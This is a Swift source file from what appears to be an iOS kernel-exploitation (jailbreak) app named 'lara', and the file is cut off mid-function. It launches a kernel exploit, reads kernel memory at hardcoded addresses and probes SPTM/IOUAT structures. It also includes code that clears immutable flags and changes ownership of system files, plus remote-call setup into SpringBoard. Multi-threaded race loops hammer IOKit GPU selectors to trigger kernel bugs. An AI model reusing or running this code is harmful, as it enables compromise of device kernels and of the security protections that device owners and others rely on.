//
//  laramgr.swift
//  lara
//
//  Created by ruter on 23.03.26.
//

import Combine
import Metal
import Foundation
import Darwin
import notify
import UIKit
import WebKit

private func loadMutablePropertyListDictionary(from url: URL) throws -> NSMutableDictionary {
    let data = try Data(contentsOf: url)
    var format = PropertyListSerialization.PropertyListFormat.binary
    let plist = try PropertyListSerialization.propertyList(
        from: data,
        options: [.mutableContainersAndLeaves],
        format: &format
    )
    guard let dict = plist as? NSMutableDictionary else {
        throw "Property list root is not a dictionary."
    }
    return dict
}

private func clearImmutableForOverwriteIfNeeded(path: String) -> String? {
    let majorVersion = ProcessInfo.processInfo.operatingSystemVersion.majorVersion

    if majorVersion >= 17 {
        let fm = FileManager.default
        if fm.isWritableFile(atPath: path) { return nil }
        let r1 = path.withCString { apfs_own($0, 501, 501) }
        let r2 = path.withCString { apfs_mod($0, UInt16(S_IFREG | 0o644)) }
        if r1 != 0 || r2 != 0 {
            return "apfs_own/apfs_mod failed: own=\(r1) mod=\(r2)"
        }
        return nil
    }

    guard majorVersion == 16 else { return nil }

    let fm = FileManager.default
    guard let attributes = try? fm.attributesOfItem(atPath: path) else { return nil }

    var updates: [FileAttributeKey: Any] = [:]
    if (attributes[.immutable] as? NSNumber)?.boolValue == true {
        updates[.immutable] = false
    }
    if (attributes[.appendOnly] as? NSNumber)?.boolValue == true {
        updates[.appendOnly] = false
    }
    guard !updates.isEmpty else { return nil }

    do {
        try fm.setAttributes(updates, ofItemAtPath: path)
        return nil
    } catch {
        return "clear immutable failed: \(error.localizedDescription)"
    }
}

final class laramgr: ObservableObject {
    var diagAgxKobj: UInt64 = 0
    // Not observed by any view; keeping it out of @Published avoids invalidating
    // every mgr observer on each log line. Bounded because LogsView uses lara.log.
    var log: String = ""
    @Published var hasOffsets: Bool = false
    @Published var dsrunning: Bool = false
    @Published var dsready: Bool = false
    @Published var dsattempted: Bool = false
    @Published var dsfailed: Bool = false
    @Published var dsprogress: Double = 0.0
    @Published var dsstatus: String = ""
    @Published var kernbase: UInt64 = 0
    @Published var kernslide: UInt64 = 0
    
    @Published var kaccessready: Bool = false
    @Published var kaccesserror: String?
    @Published var fileopinprogress: Bool = false
    @Published var testresult: String?
    #if !DISABLE_REMOTECALL
    @Published var rcrunning: Bool = false
    @Published var eligibilitystate: Bool?
    @Published var eu1progress: Double = 0.0
    @Published var eu1running: Bool = false
    @Published var eu2progress: Double = 0.0
    @Published var eu2running: Bool = false
    @Published var rcLastError: String?
    #endif
    
    @Published var vfsready: Bool = false
    @Published var vfsinitlog: String = ""
    @Published var vfsattempted: Bool = false
    @Published var vfsfailed: Bool = false
    @Published var vfsrunning: Bool = false
    @Published var vfsprogress: Double = 0.0
    @Published var sbxready: Bool = false
    @Published var sbxattempted: Bool = false
    @Published var sbxfailed: Bool = false
    @Published var sbxrunning: Bool = false
    @Published var rcready: Bool = false
    @Published var rcfailed: Bool = false
    @Published var showrespring: Bool = false
    
    @Published var showLogs: Bool = false
    @Published var appInBackground: Bool = false
    @Published var profileReady: Bool = false
    @Published var mteSafeMode: Bool = false
    @Published var mteDegradedMode: Bool = false
    
    var sbProc: RemoteCall?
    var ytProc: RemoteCall?
    private let cleanupQueue = DispatchQueue(label: "com.roooot.lara.cleanup")
    private let lifecycleLock = NSLock()
    private var _lifecycleGeneration: UInt64 = 0
    var lifecycleGeneration: UInt64 {
        get {
            lifecycleLock.lock(); defer { lifecycleLock.unlock() }
            return _lifecycleGeneration
        }
        set {
            lifecycleLock.lock(); _lifecycleGeneration = newValue; lifecycleLock.unlock()
        }
    }
    private func bumpLifecycleGeneration() {
        lifecycleLock.lock()
        _lifecycleGeneration &+= 1
        lifecycleLock.unlock()
    }
    var lifecycleTeardownInFlight = false
    var sceneIsActive = false
    var wasDsReadyBeforeLifecycle = false
    var wasRcReadyBeforeLifecycle = false
    private var vfsOpSeq = 0
    private var sbxOpSeq = 0
    var pendingTeardownReason: String?
    var pendingTeardownCompletion: (() -> Void)?
    var pendingTeardownReinitAfter: Bool = true
    var pendingTeardownWaitSeconds: Double = 3.0
    var respringInProgress: Bool = false
    @Published private(set) var backgroundSuspendInFlight = false
    private let sceneResume = SceneResume()
    private var dsRunSignal: DispatchSemaphore?
    var sceneTransitioning: Bool { backgroundSuspendInFlight || sceneResume.running }
    
    static let shared = laramgr()
    static let fontpath = "/System/Library/Fonts/Core/SFUI.ttf"
    static let italicfontpath = "/System/Library/Fonts/Core/SFUIItalic.ttf"
    static let monofontpath = "/System/Library/Fonts/Core/SFUIMono.ttf"
    init() {}

    struct AppInfo {
        let executable: String
        let displayName: String
        let bundleName: String
        let dataFolder: String
        let bundleFolder: String
    }
    
    func run(completion: ((Bool) -> Void)? = nil) {
        guard !dsrunning, !lifecycleTeardownInFlight else {
            let why = dsrunning ? "exploit already running" : "lifecycle teardown in progress"
            print("[run] blocked: \(why)")
            fflush(stdout)
            dsstatus = dsrunning ? L("Exploit already running") : L("Lifecycle teardown in progress — tap Run again")
            completion?(false)
            return
        }
        // Revalidate the signed profile on every run.  This closes the
        // fail-closed gap where a stale profile-ready flag let run() start
        // ds_run() and hit PROFILE_INCOMPLETE on an unsupported build (#106).
        let profileOK = lara_profile_init(nil, nil)
        profileReady = profileOK
        guard profileOK else {
            let machine = String(cString: lara_profile_current_machine())
            let build = String(cString: lara_profile_current_build())
            dsattempted = true
            dsfailed = true
            dsstatus = LF("Unsupported device or iOS build (%@ / %@): no signed profile available.", machine, build)
            print("[run] blocked: no signed profile for \(machine)/\(build)")
            fflush(stdout)
            logmsg("(offs) no signed profile for \(machine)/\(build); exploit disabled gracefully. Supported: iOS 27.0–27.2.1.")
            completion?(false)
            return
        }
        dsrunning = true
        dsready = false
        dsfailed = false
        dsattempted = true
        dsprogress = 0.0
        dsstatus = L("Starting exploit")
        log = ""
        print("[run] starting exploit")
        fflush(stdout)
        
        ds_set_log_callback { messageCStr in
            guard let messageCStr else { return }
            let message = String(cString: messageCStr)
            if gAutorunMode {
                print("(ds) \(message)")
                fflush(stdout)
            }
            DispatchQueue.main.async {
                laramgr.shared.logmsg("(ds) \(message)")
            }
        }
        ds_set_progress_callback { progress in
            DispatchQueue.main.async {
                laramgr.shared.dsprogress = progress
            }
        }
        ds_set_status_callback { statusCStr in
            guard let statusCStr else { return }
            let status = String(cString: statusCStr)
            DispatchQueue.main.async {
                laramgr.shared.dsstatus = localizedStatus(status)
            }
        }
        
        let runSignal = DispatchSemaphore(value: 0)
        dsRunSignal = runSignal
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let result = ds_run()
            // Wake a synchronous termination waiting for ds_run to exit before
            // it calls ds_fini()/krw_fini() on the cleanup queue.
            runSignal.signal()
            
            DispatchQueue.main.async {
                guard let self else { return }
                if self.dsRunSignal === runSignal { self.dsRunSignal = nil }
                self.dsrunning = false
                let success = result == 0 && ds_is_ready()
                if success {
                    self.dsready = true
                    self.dsfailed = false
                    self.hasOffsets = true
                    self.mteSafeMode = ds_hw_mte_enabled() != 0 && ds_mte_carrier_only() != 0
                    self.mteDegradedMode = ds_hw_mte_enabled() != 0 && ds_mte_degraded_mode() != 0
                    if self.mteSafeMode {
                        self.logmsg("MTE hardware detected: socket-carrier-only mode (ANE DMA disabled).")
                    } else if self.mteDegradedMode {
                        self.logmsg("MTE hardware detected: socket carrier unavailable; ANE fallback active (may be unstable).")
                    }
                    self.kernbase = ds_get_kernel_base()
                    self.kernslide = ds_get_kernel_slide()
                    self.logmsg("\n(ds) exploit success!")
                    self.logmsg(String(format: "(ds) kernel_base:  0x%llx", self.kernbase))
                    self.logmsg(String(format: "(ds) kernel_slide: 0x%llx\n", self.kernslide))
                    globallogger.log("(ds) exploit success!")
                    globallogger.log(String(format: "(ds) kernel_base:  0x%llx", self.kernbase))
                    globallogger.log(String(format: "(ds) kernel_slide: 0x%llx", self.kernslide))
                    globallogger.divider()
                    self.rcinit(process: "SpringBoard", migbypass: false) { [weak self] ok in
                        self?.logmsg("[SPTMDIAG] rcinit ok=\(ok)")
                        self?.runSPTMDiag()
                    }
                    if !self.sceneIsActive {
                        // The carrier was suspended (or refused setup) while
                        // backgrounded; allow the foreground path to restore it.
                        self.sceneResume.grantResume()
                    } else if !ds_carrier_active() &&
                              !self.backgroundSuspendInFlight &&
                              !self.lifecycleTeardownInFlight &&
                              self.pendingTeardownReason == nil {
                        // Setup ran while a background suspension was pending;
                        // restore the socket carrier now that we are active.
                        self.sceneResume.grantResume()
                        self.resumeAfterBackground()
                    }
                } else {
                    self.dsfailed = true
                    if self.dsstatus.isEmpty {
                        self.dsstatus = LF("Exploit failed (code %d)", result)
                    }
                    print("[run] exploit failed result=\(result) status=\(self.dsstatus)")
                    fflush(stdout)
                    self.logmsg("\nexploit failed.\n")
                    globallogger.log("exploit failed.")
                    globallogger.divider()
                }
                self.dsprogress = 1.0
                completion?(success)
                if let reason = self.pendingTeardownReason {
                    let pendingCompletion = self.pendingTeardownCompletion
                    let pendingReinit = self.pendingTeardownReinitAfter
                    let pendingWait = self.pendingTeardownWaitSeconds
                    self.pendingTeardownReason = nil
                    self.pendingTeardownCompletion = nil
                    self.pendingTeardownReinitAfter = true
                    self.pendingTeardownWaitSeconds = 3.0
                    self.performLifecycleTeardown(reason: reason, completion: pendingCompletion,
                                                  reinitAfter: pendingReinit,
                                                  waitSeconds: pendingWait)
                }
            }
        }
    }
    
    func diagDumpObject(_ tag: String, _ obj: UInt64) {
        var head = "[SPTMDIAG] \(tag) head:"
        for off in stride(from: 0, through: 0x40, by: 8) {
            head += String(format: " +%x=%llx", off, ds_kread64(obj + UInt64(off)))
        }
        self.logmsg(head)
        var body = "[SPTMDIAG] \(tag) body:"
        for off in stride(from: 0x1e0, through: 0x320, by: 8) {
            body += String(format: " +%x=%llx", off, ds_kread64(obj + UInt64(off)))
        }
        self.logmsg(body)
        var watch = "[SPTMDIAG] \(tag) ptrv:"
        for off in stride(from: 0x1e0, through: 0x320, by: 8) {
            let v = ds_kread64(obj + UInt64(off))
            if v >= 0xffffff0000000000 { watch += String(format: " %x->%llx", off, ds_kread64(v)) }
        }
        self.logmsg(watch)
    }

    func diagIOKit() {
        guard let h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else { return }
        typealias MatchingFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias GetSvcFn = @convention(c) (UInt32, UnsafeRawPointer?) -> UInt32
        typealias IterFn = @convention(c) (UInt32, UnsafePointer<CChar>, UnsafeMutablePointer<UInt32>) -> Int32
        typealias NextFn = @convention(c) (UInt32) -> UInt32
        typealias GetIDFn = @convention(c) (UInt32, UnsafeMutablePointer<UInt64>) -> Int32
        typealias GetNameFn = @convention(c) (UInt32, UnsafeMutablePointer<CChar>) -> Int32
        typealias ParentFn = @convention(c) (UInt32, UnsafePointer<CChar>, UnsafeMutablePointer<UInt32>) -> Int32
        typealias ReleaseFn = @convention(c) (UInt32) -> Int32
        guard let sMatch = dlsym(h, "IOServiceMatching"), let sGet = dlsym(h, "IOServiceGetMatchingService"),
              let sChild = dlsym(h, "IORegistryEntryGetChildIterator"), let sNext = dlsym(h, "IOIteratorNext"),
              let sID = dlsym(h, "IORegistryEntryGetRegistryEntryID"), let sName = dlsym(h, "IORegistryEntryGetName"),
              let sParent = dlsym(h, "IORegistryEntryGetParentEntry"), let sRel = dlsym(h, "IOObjectRelease") else { return }
        let match = unsafeBitCast(sMatch, to: MatchingFn.self)
        let get = unsafeBitCast(sGet, to: GetSvcFn.self)
        let childIter = unsafeBitCast(sChild, to: IterFn.self)
        let next = unsafeBitCast(sNext, to: NextFn.self)
        let getID = unsafeBitCast(sID, to: GetIDFn.self)
        let getName = unsafeBitCast(sName, to: GetNameFn.self)
        let parentFn = unsafeBitCast(sParent, to: ParentFn.self)
        let rel = unsafeBitCast(sRel, to: ReleaseFn.self)
        func nm(_ e: UInt32) -> String {
            var b = [CChar](repeating: 0, count: 128)
            _ = getName(e, &b)
            return String(cString: b)
        }
        func eid(_ e: UInt32) -> UInt64 {
            var v: UInt64 = 0
            _ = getID(e, &v)
            return v
        }
        func dumpChildren(_ e: UInt32, _ tag: String) {
            var it: UInt32 = 0
            let kr = "IOService".withCString { childIter(e, $0, &it) }
            if kr != 0 { self.dlog("[SPTMDIAG] \(tag) children kr=\(kr)"); return }
            var n = 0
            while true {
                let c = next(it)
                if c == 0 { break }
                self.dlog("[SPTMDIAG] \(tag) child: \(nm(c)) id=\(eid(c))")
                n += 1
                if n > 60 { break }
                _ = rel(c)
            }
            _ = rel(it)
        }
        var svc: UInt32 = 0
        for cls in ["AGXAcceleratorG13", "AGXAccelerator", "IOGPU"] {
            if let d = cls.withCString({ match($0) }) {
                let s0 = get(0, d)
                if s0 != 0 { svc = s0; self.dlog("[SPTMDIAG] agx matched cls=\(cls) svc=\(s0) name=\(nm(s0)) id=\(eid(s0))"); break }
            }
        }
        if svc == 0 { self.dlog("[SPTMDIAG] agx service none"); return }
        let tk = ds_krw_task()
        let kobj = task_get_ipc_port_kobject(tk, svc)
        self.diagAgxKobj = kobj
        self.dlog(String(format: "[SPTMDIAG] agx task=%llx kobj=%llx", tk, kobj))
        if kobj != 0 {
            self.diagDumpObject("agxobj", kobj)
            self.diagPtrs("agxobj", kobj, 0x800)
        }
        dumpChildren(svc, "agx")
        var parent: UInt32 = 0
        let kp = "IOService".withCString { parentFn(svc, $0, &parent) }
        if kp == 0 && parent != 0 {
            self.dlog("[SPTMDIAG] agx parent: \(nm(parent)) id=\(eid(parent))")
            dumpChildren(parent, "agxparent")
            _ = rel(parent)
        } else {
            self.dlog("[SPTMDIAG] agx parent kr=\(kp)")
        }
        _ = rel(svc)
    }


    func diagPtrs(_ tag: String, _ obj: UInt64, _ limit: Int) {
        for off in stride(from: 0, to: limit, by: 8) {
            let v = ds_kread64(obj + UInt64(off))
            if v >= 0xffffff0000000000 && v < 0xfffffffe00000000 {
                self.dlog(String(format: "[SPTMDIAG] %@ +%x=%llx first=%llx", tag, off, v, ds_kread64(v)))
            }
        }
    }

    func diagSptmCounter(_ name: String) -> (UInt64, Int32) {
        var v: UInt64 = 0
        var sz = MemoryLayout<UInt64>.size
        errno = 0
        let r = name.withCString { sysctlbyname($0, &v, &sz, nil, 0) }
        let e = errno
        return r == 0 ? (v, 0) : (0xdeadbeefdeadbeef, e)
    }

    func diagSptmCounters(_ tag: String) {
        let names = ["RETYPES", "SWWA_TLBI_ASID", "SWWA_TLBI_ALL", "UAT_UNMAP_PROCESSED", "UAT_UNMAP_MARKED", "UAT_UNMAP_UNMARKED"]
        var line = "[SPTMDIAG] sptmctr \(tag):"
        for n in names {
            let (v, e) = self.diagSptmCounter("kern.sptm.event_counters." + n)
            if e == 0 { line += String(format: " %@=%llu", n, v) }
            else { line += String(format: " %@=ERR%u", n, e) }
        }
        self.logmsg(line)
    }

    func diagSnap(_ base: UInt64, _ len: Int) -> [UInt64] {
        var a = [UInt64]()
        a.reserveCapacity(len / 8)
        for off in stride(from: 0, to: len, by: 8) { a.append(ds_kread64(base + UInt64(off))) }
        return a
    }

    func diagDiffSnap(_ tag: String, _ base: UInt64, _ a: [UInt64], _ b: [UInt64]) {
        var n = 0
        for i in 0..<min(a.count, b.count) {
            if a[i] != b[i] {
                self.dlog(String(format: "[SPTMDIAG] diff %@ +%x %llx -> %llx", tag, i * 8, a[i], b[i]))
                n += 1
            }
        }
        self.dlog("[SPTMDIAG] diff \(tag) changed=\(n) of \(a.count)")
    }

    func diagTriggerMetal() {
        guard let dev = MTLCreateSystemDefaultDevice() else { self.dlog("[SPTMDIAG] metal no device"); return }
        self.dlog("[SPTMDIAG] metal dev=\(dev.name)")
        var rpso: MTLRenderPipelineState? = nil
        var rtex: MTLTexture? = nil
        let rsrc = "#include <metal_stdlib>\nusing namespace metal;\nvertex float4 vmain(uint vid [[vertex_id]]) { return float4(float(vid), 0.0, 0.0, 1.0); }\nfragment float4 fmain() { return float4(1.0, 0.0, 0.0, 1.0); }\n"
        if let lib = try? dev.makeLibrary(source: rsrc, options: nil),
           let vf = lib.makeFunction(name: "vmain"), let ff = lib.makeFunction(name: "fmain") {
            let pd = MTLRenderPipelineDescriptor()
            pd.vertexFunction = vf
            pd.fragmentFunction = ff
            pd.colorAttachments[0].pixelFormat = .bgra8Unorm
            rpso = try? dev.makeRenderPipelineState(descriptor: pd)
        }
        let td = MTLTextureDescriptor.texture2DDescriptor(pixelFormat: .bgra8Unorm, width: 64, height: 64, mipmapped: false)
        td.usage = [.renderTarget]
        rtex = dev.makeTexture(descriptor: td)
        self.dlog("[SPTMDIAG] metal render pso=\(rpso != nil ? 1 : 0) tex=\(rtex != nil ? 1 : 0)")
        let cp = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0].appendingPathComponent("sptm_race.checkpoint")
        if FileManager.default.fileExists(atPath: cp.path) { self.dlog("[SPTMDIAG] previous trigger checkpoint present (possible panic)") }
        self.diagSptmCounters("before")
        let slide = self.kernslide
        let gbase = 0xfffffff00ad76000 + slide
        let snapG0 = self.diagSnap(gbase, 0x800)
        let snapA0 = self.diagAgxKobj != 0 ? self.diagSnap(self.diagAgxKobj, 0x800) : []
        try? "SPTMRACE".write(to: cp, atomically: true, encoding: .utf8)
        let stop = DiagStop()
        self.dlog("[SPTMDIAG] metal control wait 6s (no trigger)")
        DispatchQueue.global().asyncAfter(deadline: .now() + 6) {
            let snapGc = self.diagSnap(gbase, 0x800)
            self.diagDiffSnap("ctrl_ioat", gbase, snapG0, snapGc)
            var snapAc: [UInt64] = []
            if self.diagAgxKobj != 0 && !snapA0.isEmpty {
                snapAc = self.diagSnap(self.diagAgxKobj, 0x800)
                self.diagDiffSnap("ctrl_agxobj", self.diagAgxKobj, snapA0, snapAc)
            }
            for tid in 0..<4 {
                DispatchQueue.global(qos: .userInitiated).async {
                    var n = 0
                    let t0 = Date()
                    while !stop.stop && Date().timeIntervalSince(t0) < 30 {
                        autoreleasepool { _ = dev.makeCommandQueue() }
                        n += 1
                        usleep(2000)
                    }
                    self.dlog("[SPTMDIAG] metal churn done tid=\(tid) n=\(n)")
                }
            }
            DispatchQueue.global(qos: .utility).async {
                guard let q = dev.makeCommandQueue() else { return }
                var n = 0
                let t0 = Date()
                while !stop.stop && Date().timeIntervalSince(t0) < 30 {
                    autoreleasepool {
                        if let cb = q.makeCommandBuffer() { cb.commit(); cb.waitUntilCompleted() }
                    }
                    n += 1
                    usleep(40000)
                }
                self.dlog("[SPTMDIAG] metal idlewake done n=\(n)")
            }
            if let pso = rpso, let tex = rtex {
                DispatchQueue.global(qos: .userInitiated).async {
                    guard let rq = dev.makeCommandQueue() else { return }
                    var rn = 0
                    let rt0 = Date()
                    while !stop.stop && Date().timeIntervalSince(rt0) < 30 {
                        autoreleasepool {
                            let cb = rq.makeCommandBuffer()
                            let rp = MTLRenderPassDescriptor()
                            rp.colorAttachments[0].texture = tex
                            rp.colorAttachments[0].loadAction = .clear
                            rp.colorAttachments[0].storeAction = .dontCare
                            rp.colorAttachments[0].clearColor = MTLClearColor(red: 0, green: 0, blue: 0, alpha: 1)
                            if let enc = cb?.makeRenderCommandEncoder(descriptor: rp) {
                                enc.setRenderPipelineState(pso)
                                enc.drawPrimitives(type: .triangle, vertexStart: 0, vertexCount: 3)
                                enc.endEncoding()
                            }
                            cb?.commit()
                            cb?.waitUntilCompleted()
                        }
                        rn += 1
                    }
                    self.dlog("[SPTMDIAG] metal render churn done n=\(rn)")
                }
            }
            self.dlog("[SPTMDIAG] metal trigger armed 30s aggressive (after 6s control)")
            DispatchQueue.global().asyncAfter(deadline: .now() + 31) {
                stop.stop = true
                self.diagSptmCounters("after")
                let snapG1 = self.diagSnap(gbase, 0x800)
                self.diagDiffSnap("ioat_globals", gbase, snapGc, snapG1)
                if self.diagAgxKobj != 0 && !snapA0.isEmpty {
                    let snapA1 = self.diagSnap(self.diagAgxKobj, 0x800)
                    if snapAc.count == snapA1.count {
                        self.diagDiffSnap("agxobj", self.diagAgxKobj, snapAc, snapA1)
                    }
                }
                try? FileManager.default.removeItem(at: cp)
            }
        }
    }

    func diagIOGPUProbe() {
        guard let h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else { return }
        typealias MatchFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias GetFn = @convention(c) (UInt32, UnsafeRawPointer?) -> UInt32
        typealias OpenFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>) -> Int32
        typealias ScalarFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias CloseFn = @convention(c) (UInt32) -> Int32
        typealias MethodFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        guard let sM = dlsym(h, "IOServiceMatching"), let sG = dlsym(h, "IOServiceGetMatchingService"),
              let sO = dlsym(h, "IOServiceOpen"), let sS = dlsym(h, "IOConnectCallScalarMethod"),
              let sC = dlsym(h, "IOServiceClose"), let sMe = dlsym(h, "IOConnectCallMethod") else { self.dlog("[SPTMDIAG] gpuprobe dlsym fail"); return }
        let match = unsafeBitCast(sM, to: MatchFn.self)
        let get = unsafeBitCast(sG, to: GetFn.self)
        let open = unsafeBitCast(sO, to: OpenFn.self)
        let scalar = unsafeBitCast(sS, to: ScalarFn.self)
        let close = unsafeBitCast(sC, to: CloseFn.self)
        let method = unsafeBitCast(sMe, to: MethodFn.self)
        for name in ["IOGPUDevice", "AGXAcceleratorG13P", "AGXAcceleratorG13"] {
            guard let d = name.withCString({ match($0) }) else { continue }
            let svc = get(0, d)
            if svc == 0 { self.dlog("[SPTMDIAG] gpuprobe \(name): no service"); continue }
            var conn: UInt32 = 0
            let kr = open(svc, mach_task_self_, 1, &conn)
            self.dlog("[SPTMDIAG] gpuprobe \(name): svc=\(svc) open_kr=\(kr) conn=\(conn)")
            if kr == 0 && conn != 0 {
                // sel 6: s_new_command_queue — struct in 0x410, struct out 16, no scalars
                var qin = [UInt8](repeating: 0, count: 0x410)
                var qout = [UInt8](repeating: 0, count: 16)
                var qoutSz = 16
                let r6 = qin.withUnsafeBytes { ip in
                    qout.withUnsafeMutableBytes { op in
                        method(conn, 6, nil, 0, ip.baseAddress, 0x410, nil, nil, op.baseAddress, &qoutSz)
                    }
                }
                let qid = qout.withUnsafeBytes { $0.load(as: UInt64.self) }
                self.dlog(String(format: "[SPTMDIAG] gpuprobe sel6 kr=0x%08x outSz=%d qid=%llu", UInt32(bitPattern: r6), qoutSz, qid))
                if r6 == 0 {
                    var sIn7: [UInt64] = [qid]
                    let r7 = method(conn, 7, &sIn7, 1, nil, 0, nil, nil, nil, nil)
                    self.dlog(String(format: "[SPTMDIAG] gpuprobe sel7 kr=0x%08x", UInt32(bitPattern: r7)))
                }
                // sel 8: s_new_resource — struct in 0x100 (size u64 at +72), struct out 0x1000
                var rin = [UInt8](repeating: 0, count: 0x100)
                rin.withUnsafeMutableBytes { $0.storeBytes(of: UInt64(0x4000), toByteOffset: 72, as: UInt64.self) }
                var rout = [UInt8](repeating: 0, count: 0x1000)
                var routSz = 0x1000
                let r8 = rin.withUnsafeBytes { ip in
                    rout.withUnsafeMutableBytes { op in
                        method(conn, 8, nil, 0, ip.baseAddress, 0x100, nil, nil, op.baseAddress, &routSz)
                    }
                }
                let rid = rout.withUnsafeBytes { $0.load(fromByteOffset: 36, as: UInt32.self) }
                self.dlog(String(format: "[SPTMDIAG] gpuprobe sel8 kr=0x%08x outSz=%d rid=%u", UInt32(bitPattern: r8), routSz, rid))
                if r8 == 0 {
                    var sIn9: [UInt64] = [UInt64(rid)]
                    let r9 = method(conn, 9, &sIn9, 1, nil, 0, nil, nil, nil, nil)
                    self.dlog(String(format: "[SPTMDIAG] gpuprobe sel9 kr=0x%08x", UInt32(bitPattern: r9)))
                }
                // v21: IOKit queue (sel6/7) + resource (sel8/9) churn over the open connection
                let ichurnStop = DiagStop()
                for tid in 0..<3 {
                    DispatchQueue.global(qos: .userInitiated).async {
                        var n = 0
                        let t0 = Date()
                        while !ichurnStop.stop && Date().timeIntervalSince(t0) < 30 {
                            var qin = [UInt8](repeating: 0, count: 0x410)
                            var qout = [UInt8](repeating: 0, count: 16)
                            var qsz = 16
                            let rq = qin.withUnsafeBytes { ip in
                                qout.withUnsafeMutableBytes { op in
                                    method(conn, 6, nil, 0, ip.baseAddress, 0x410, nil, nil, op.baseAddress, &qsz)
                                }
                            }
                            if rq == 0 {
                                let q = qout.withUnsafeBytes { $0.load(as: UInt64.self) }
                                var sa: [UInt64] = [q]
                                _ = method(conn, 7, &sa, 1, nil, 0, nil, nil, nil, nil)
                                n += 1
                            } else { usleep(500) }
                        }
                        self.dlog("[SPTMDIAG] iokit qchurn done tid=\(tid) n=\(n)")
                    }
                }
                for tid in 0..<2 {
                    DispatchQueue.global(qos: .utility).async {
                        var n = 0
                        let t0 = Date()
                        while !ichurnStop.stop && Date().timeIntervalSince(t0) < 30 {
                            var rin = [UInt8](repeating: 0, count: 0x100)
                            rin.withUnsafeMutableBytes { $0.storeBytes(of: UInt64(0x4000), toByteOffset: 72, as: UInt64.self) }
                            var rout = [UInt8](repeating: 0, count: 0x1000)
                            var rsz = 0x1000
                            let rr = rin.withUnsafeBytes { ip in
                                rout.withUnsafeMutableBytes { op in
                                    method(conn, 8, nil, 0, ip.baseAddress, 0x100, nil, nil, op.baseAddress, &rsz)
                                }
                            }
                            if rr == 0 {
                                let rid = rout.withUnsafeBytes { $0.load(fromByteOffset: 36, as: UInt32.self) }
                                var s9: [UInt64] = [UInt64(rid)]
                                _ = method(conn, 9, &s9, 1, nil, 0, nil, nil, nil, nil)
                                n += 1
                            } else { usleep(500) }
                        }
                        self.dlog("[SPTMDIAG] iokit rchurn done tid=\(tid) n=\(n)")
                    }
                }
                // v29: extra AGX connections, 2 qchurn threads each
                for ci in 0..<3 {
                    var c2: UInt32 = 0
                    let kr2 = open(svc, mach_task_self_, 1, &c2)
                    if kr2 == 0 && c2 != 0 {
                        self.dlog("[SPTMDIAG] extra conn ci=\(ci) conn=\(c2)")
                        for tid in 0..<2 {
                            DispatchQueue.global(qos: .userInitiated).async {
                                var n = 0
                                let t0 = Date()
                                while !ichurnStop.stop && Date().timeIntervalSince(t0) < 30 {
                                    var qin = [UInt8](repeating: 0, count: 0x410)
                                    var qout = [UInt8](repeating: 0, count: 16)
                                    var qsz = 16
                                    let rq = qin.withUnsafeBytes { ip in
                                        qout.withUnsafeMutableBytes { op in
                                            method(c2, 6, nil, 0, ip.baseAddress, 0x410, nil, nil, op.baseAddress, &qsz)
                                        }
                                    }
                                    if rq == 0 {
                                        let q = qout.withUnsafeBytes { $0.load(as: UInt64.self) }
                                        var sa: [UInt64] = [q]
                                        _ = method(c2, 7, &sa, 1, nil, 0, nil, nil, nil, nil)
                                        n += 1
                                    } else { usleep(500) }
                                }
                                self.dlog("[SPTMDIAG] extra qchurn ci=\(ci) tid=\(tid) n=\(n)")
                            }
                        }
                    } else {
                        self.dlog("[SPTMDIAG] extra open fail ci=\(ci) kr=\(kr2)")
                    }
                }
                DispatchQueue.global().asyncAfter(deadline: .now() + 31) { ichurnStop.stop = true }
                self.dlog("[SPTMDIAG] iokit churn armed 30s (3 qthreads + 2 rthreads)")
            }
            _ = close(svc)
        }
    }

final class DiagStop { var stop = false }

    // SPTM / IOUAT diagnostic snapshot (A14 iPhone13,1 / 24A446 static addresses, slide added)
    func runSPTMDiag() {
        let slide = self.kernslide
        let st = ds_kread32(0xfffffff00ad76690 + slide)
        let mode = ds_kread64(0xfffffff00ad76698 + slide)
        let v6a8 = ds_kread64(0xfffffff00ad766a8 + slide)
        let v6a0 = ds_kread64(0xfffffff00ad766a0 + slide)
        let gpuobj = ds_kread64(0xfffffff007c52578 + slide)
        let uat = ds_kread64(0xfffffff0270921b8 + slide)
        // v26: SPTM runtime base = kernbase - 0x20000000 (from panic log SPTM load address);
        // static global [0xfffffff0270921b8] is G, at SPTM image offset 0x8e1b8.
        let gptrAddr = self.kernbase - 0x20000000 + 0x8e1b8
        let uatG = ds_kread64(gptrAddr)
        self.dlog(String(format: "[SPTMDIAG] Gptr addr=0x%016llx val=0x%016llx slide_ver=0x%016llx", gptrAddr, uatG, uat))
        if uatG >= 0xffffff0000000000 {
            var gd = "[SPTMDIAG] G:"
            for off in stride(from: 0, to: 0x40, by: 8) { gd += String(format: " +%x=%llx", off, ds_kread64(uatG + UInt64(off))) }
            for off in [0x60, 0x78, 0x80, 0x82, 0x138, 0x1a0, 0x638] { gd += String(format: " +%x=%llx", off, ds_kread64(uatG + UInt64(off))) }
            self.dlog(gd)
            let ttb = ds_kread64(uatG + 0x78)
            var tb = "[SPTMDIAG] TTBAT ptr=0x\(String(ttb, radix: 16)):"
            if ttb >= 0xffffff0000000000 { for i in 0..<8 { tb += String(format: " +%x=%llx", i * 8, ds_kread64(ttb + UInt64(i * 8))) } }
            self.dlog(tb)
            DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 40) {
                if ttb < 0xffffff0000000000 { return }
                var tb2 = "[SPTMDIAG] TTBAT-post:"
                for i in 0..<8 { tb2 += String(format: " +%x=%llx", i * 8, ds_kread64(ttb + UInt64(i * 8))) }
                self.dlog(tb2)
            }
            let hp = ds_kread64(uatG + 0x138)
